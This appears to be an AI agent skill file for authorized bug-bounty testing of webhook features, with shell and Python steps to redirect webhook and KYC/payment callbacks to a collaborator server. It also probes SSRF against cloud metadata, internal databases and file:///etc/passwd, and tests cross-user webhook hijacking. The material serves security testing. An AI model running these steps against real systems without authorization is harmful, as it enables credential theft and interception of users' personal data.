---
name: webhook-pii
description: "Invoke this skill when the target has webhook, callback URL, or notification delivery features and the task is finding PII exposure through webhook manipulation: redirecting webhook payloads containing user PII to an attacker-controlled server, testing if payment/KYC/notification callbacks include sensitive user data, webhook URL forgery to intercept other users' event notifications, server-side request forgery via webhook URL parameter to reach internal endpoints returning user data, and testing whether webhook delivery includes unmasked PII fields. Bug bounty and authorized engagement use only."
---

# Webhook and Callback PII Interception

Under an **authorized** engagement, test webhook and callback URL features for PII leakage. Webhooks deliver event notifications — payment confirmations, KYC status updates, order notifications — and frequently carry user PII in the payload. When a webhook URL can be set to an attacker-controlled server, the attacker receives every notification including real user data. When the webhook delivery includes unmasked PII, it represents unauthorized data exposure. All testing uses your own test account and an interactsh/collaborator server you control.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Setting your own test account's webhook URL to your interactsh server | Redirecting other users' webhook URLs to your server |
| Receiving your own account's notification payload on your collaborator | Intercepting real payment callbacks or KYC callbacks of real users |
| Testing SSRF via webhook URL to reach internal services | Using discovered SSRF to access real user data beyond one confirming response |
| Registering a webhook and triggering a test event | Triggering payment events or actions that have real financial consequences |

## Phase 1: Start collaborator server

```bash
# Start interactsh-client to receive webhook callbacks
interactsh-client -server oast.pro &
# Note your collaborator URL: <random>.oast.pro
COLLAB_URL="https://<your-id>.oast.pro"
echo "Collaborator: $COLLAB_URL"

# Alternative: use interactsh web UI at app.interactsh.com
# Or webhook.site for quick testing (less private)
```

## Phase 2: Discover webhook configuration points

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# API endpoints that accept webhook URLs
WEBHOOK_PATHS=(
    "/api/webhooks"
    "/api/settings/webhooks"
    "/api/notifications/webhook"
    "/api/integrations/webhook"
    "/api/account/webhook"
    "/api/callbacks"
    "/api/notify"
    "/webhook/register"
    "/api/payment/webhook"
    "/api/kyc/callback"
    "/settings/developer/webhooks"
    "/api/v1/webhooks"
)

for path in "${WEBHOOK_PATHS[@]}"; do
    status=$(curl -s -o /dev/null -w "%{http_code}" "${TARGET}${path}" \
        -H "Cookie: session=${SESSION}")
    [ "$status" != "404" ] && echo "${path}: HTTP ${status}"
done

# Also check JS bundles for webhook URL patterns
curl -s "${TARGET}/" | grep -oP 'src="([^"]+\.js)"' | cut -d'"' -f2 | while read js; do
    curl -s "${TARGET}${js}" | grep -iE "webhook|callback|notify_url|notification_url|hook_url"
done
```

## Phase 3: Register webhook and inspect payload

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
COLLAB_URL="https://<your-id>.oast.pro"

# Register your collaborator as the webhook URL
curl -s -X POST "${TARGET}/api/webhooks" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d "{
        \"url\": \"${COLLAB_URL}/webhook-test\",
        \"events\": [\"order.created\", \"payment.success\", \"kyc.approved\", \"user.updated\", \"all\"],
        \"active\": true
    }" | jq .

# Trigger an event to populate the webhook
# e.g., place a test order, update profile, etc.
curl -s -X POST "${TARGET}/api/orders" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d '{"product_id": "test", "quantity": 1}' | jq .

# Check your collaborator for the received payload
# Monitor interactsh output or check collaborator dashboard

echo "Check your collaborator at: ${COLLAB_URL}"
echo "Payload fields to look for in webhook: user.phone, user.email, user.address, user.id_card, payment.card_last4, kyc.document_url"
```

## Phase 4: Webhook URL to SSRF

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# Webhook URL input may be fetched server-side → SSRF
# Test with internal addresses

SSRF_URLS=(
    "http://169.254.169.254/latest/meta-data/"          # AWS metadata
    "http://metadata.google.internal/computeMetadata/v1/"  # GCP metadata
    "http://169.254.169.254/metadata/instance"          # Azure metadata
    "http://localhost:8080/admin"                         # Internal admin
    "http://127.0.0.1:6379/"                             # Redis
    "http://127.0.0.1:9200/"                             # Elasticsearch
    "http://127.0.0.1:27017/"                            # MongoDB
    "http://internal-api.example.com/admin/users"        # Internal API
    "http://10.0.0.1/"                                   # Internal network
    "file:///etc/passwd"                                  # Local file read
)

for ssrf_url in "${SSRF_URLS[@]}"; do
    echo "Testing SSRF via webhook: $ssrf_url"
    response=$(curl -s -X POST "${TARGET}/api/webhooks" \
        -H "Cookie: session=${SESSION}" \
        -H "Content-Type: application/json" \
        -d "{\"url\": \"${ssrf_url}\", \"test\": true}" | jq .)
    
    # Also trigger a test delivery to the SSRF URL
    curl -s -X POST "${TARGET}/api/webhooks/test" \
        -H "Cookie: session=${SESSION}" \
        -H "Content-Type: application/json" \
        -d "{\"url\": \"${ssrf_url}\"}" | jq .
    
    echo "$response"
done

# Check collaborator to see if AWS metadata was fetched
# If metadata endpoint was reached: escalate to cloud credential theft
```

## Phase 5: Webhook URL for other users (IDOR)

```bash
TARGET="https://target.example.com"
SESSION_A="<account-A-session>"
B_ID="<account-B-id>"
COLLAB_URL="https://<your-id>.oast.pro"

# Can account A set a webhook for account B?
# If B's events are delivered to A's collaborator → cross-user webhook IDOR

# Try setting webhook on B's account using A's session
curl -s -X POST "${TARGET}/api/users/${B_ID}/webhooks" \
    -H "Cookie: session=${SESSION_A}" \
    -H "Content-Type: application/json" \
    -d "{\"url\": \"${COLLAB_URL}/b-webhook\", \"events\": [\"all\"]}" | jq .

# Try modifying B's existing webhook
curl -s -X PUT "${TARGET}/api/webhooks/<B_webhook_id>" \
    -H "Cookie: session=${SESSION_A}" \
    -H "Content-Type: application/json" \
    -d "{\"url\": \"${COLLAB_URL}/b-webhook\"}" | jq .
```

## Phase 6: Payment callback PII exposure

Payment providers (Stripe, PayPal, Alipay, etc.) send webhook callbacks to the merchant:

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# Trigger a payment flow and monitor what the callback includes
# Common payment webhook payload fields that may contain PII:
# - customer.email, customer.phone, customer.name
# - billing_details.address (full address)
# - metadata.user_id, metadata.phone, metadata.id_card
# - card.last4, card.brand, card.funding
# - payer_info.email, payer_info.first_name, payer_info.last_name

# Check what payment webhook endpoint the app uses
curl -s "${TARGET}/" | grep -iE "stripe|paypal|alipay|wechat|payment" | head -5
curl -s "${TARGET}/api/payment/callback" -X POST \
    -H "Content-Type: application/json" \
    -d '{"test": true}' | jq .

# Check if payment callback URL is configurable (and can be redirected)
curl -s "${TARGET}/api/payment/settings" \
    -H "Cookie: session=${SESSION}" | jq '{callback_url, webhook_url, notify_url}'
```

## Phase 7: KYC/identity verification callback PII

KYC callbacks are highest severity — they contain document images and identity data:

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
COLLAB_URL="https://<your-id>.oast.pro"

# KYC providers send callbacks when verification completes
# The callback often includes: document_url, face_url, extracted_data (name, dob, id_number)

# Check KYC callback URL configuration
curl -s "${TARGET}/api/kyc/settings" \
    -H "Cookie: session=${SESSION}" | jq .

# Try setting KYC callback to collaborator
curl -s -X POST "${TARGET}/api/kyc/callback-url" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d "{\"callback_url\": \"${COLLAB_URL}/kyc\"}" | jq .

# Submit a KYC application and watch collaborator for the callback payload
curl -s -X POST "${TARGET}/api/kyc/submit" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d '{"document_type": "id_card", "test_mode": true}' | jq .

echo "Monitor collaborator for KYC callback. Fields to look for:"
echo "name, id_number, date_of_birth, address, document_url, face_url, extracted_data"
```

## Phase 8: Check webhook payload for unmasked PII

Even without URL manipulation, verify what fields the webhook includes:

```bash
# If you have access to webhook delivery logs in the app settings:
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# Check webhook delivery history
curl -s "${TARGET}/api/webhooks/deliveries" \
    -H "Cookie: session=${SESSION}" | jq '.[0].payload'

# Check webhook event logs
curl -s "${TARGET}/api/webhooks/logs" \
    -H "Cookie: session=${SESSION}" | jq '.[0]'

# Deliveries endpoint often shows what was sent — including PII fields
# phone_number, email, full_name, national_id, home_address in the payload body

python3 - << 'PYEOF'
import subprocess, json

SESSION = "<your-session-cookie>"
TARGET = "https://target.example.com"

PII_FIELDS = ["phone","email","mobile","name","address","id_card","national_id","dob","passport","bank"]

result = subprocess.run(
    ["curl", "-s", f"{TARGET}/api/webhooks/deliveries",
     "-H", f"Cookie: session={SESSION}"],
    capture_output=True, text=True, timeout=10
)

try:
    deliveries = json.loads(result.stdout)
    for delivery in (deliveries if isinstance(deliveries, list) else deliveries.get("data", [])):
        payload = delivery.get("payload", delivery.get("body", {}))
        if isinstance(payload, str):
            try:
                payload = json.loads(payload)
            except:
                pass
        
        def find_pii(obj, path=""):
            if isinstance(obj, dict):
                for k, v in obj.items():
                    new_path = f"{path}.{k}" if path else k
                    if any(f in k.lower() for f in PII_FIELDS) and v:
                        val = str(v)
                        print(f"PII in webhook payload: {new_path} = {val[:4]}***")
                    find_pii(v, new_path)
            elif isinstance(obj, list):
                for i, item in enumerate(obj[:3]):
                    find_pii(item, f"{path}[{i}]")
        
        find_pii(payload)
except:
    pass
PYEOF
```

## Tools

| Tool | Use | Notes |
|------|-----|-------|
| interactsh-client | OOB callback server to receive webhook payloads | Available after rebuild |
| curl | Register webhooks, trigger events, probe SSRF | Always available |
| python3 | Parse webhook delivery logs for PII fields | Always available |
| nuclei | SSRF detection templates | `nuclei -t vulnerabilities/ssrf/` |

## Completion self-check

- [ ] All webhook/callback configuration endpoints were identified.
- [ ] Collaborator URL was registered as the webhook target for your test account.
- [ ] At least one event was triggered to populate the webhook delivery.
- [ ] Collaborator received the payload; all fields were inspected for PII.
- [ ] Webhook URL was tested for SSRF (internal addresses, cloud metadata).
- [ ] Cross-user webhook IDOR was tested (account A setting webhook for account B).
- [ ] Payment and KYC callback endpoints were specifically tested.
- [ ] Webhook delivery history/logs were checked for unmasked PII fields.
- [ ] Evidence includes the webhook payload received by collaborator with masked PII values.
